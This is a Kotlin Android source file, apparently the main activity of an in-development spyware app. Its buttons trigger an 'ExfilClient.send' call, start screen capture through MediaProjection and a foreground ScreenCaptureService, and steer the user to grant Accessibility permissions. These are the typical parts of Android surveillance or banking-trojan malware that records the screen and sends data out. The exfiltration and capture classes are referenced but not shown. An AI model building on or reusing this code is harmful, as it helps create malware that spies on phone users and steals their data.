package com.ujicoba

import android.Manifest
import android.content.Intent
import android.content.pm.PackageManager
import android.media.projection.MediaProjectionManager
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.util.Log
import android.widget.Button
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat

class MainActivity : AppCompatActivity() {
    private val REQ_CAPTURE = 1001
    private val REQ_NOTIF = 1002
    private val TAG = "UjiCobaMain"

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        Log.d(TAG, "onCreate started")

        try {
            setContentView(R.layout.activity_main)
            Log.d(TAG, "setContentView OK")

            findViewById<Button>(R.id.btnTest).setOnClickListener {
                Log.d(TAG, "btnTest clicked")
                ExfilClient.send("TEST|ping|from MainActivity")
            }

            findViewById<Button>(R.id.btnCapture).setOnClickListener {
                Log.d(TAG, "btnCapture clicked")
                requestCapture()
            }

            findViewById<Button>(R.id.btnAccessibility).setOnClickListener {
                Log.d(TAG, "btnAccessibility clicked")
                startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
            }
        } catch (e: Exception) {
            Log.e(TAG, "onCreate error", e)
        }

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            if (ContextCompat.checkSelfPermission(this, Manifest.permission.POST_NOTIFICATIONS)
                != PackageManager.PERMISSION_GRANTED) {
                ActivityCompat.requestPermissions(
                    this,
                    arrayOf(Manifest.permission.POST_NOTIFICATIONS),
                    REQ_NOTIF
                )
            }
        }
    }

    private fun requestCapture() {
        try {
            val mpm = getSystemService(MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
            startActivityForResult(mpm.createScreenCaptureIntent(), REQ_CAPTURE)
        } catch (e: Exception) {
            Log.e(TAG, "requestCapture error", e)
        }
    }

    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        Log.d(TAG, "onActivityResult: req=$requestCode res=$resultCode data=${data != null}")
        if (requestCode == REQ_CAPTURE && resultCode == RESULT_OK && data != null) {
            val i = Intent(this, ScreenCaptureService::class.java)
            i.putExtra("code", resultCode)
            i.putExtra("data", data)
            ContextCompat.startForegroundService(this, i)
            Log.d(TAG, "startForegroundService called")
            startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
        }
    }
}
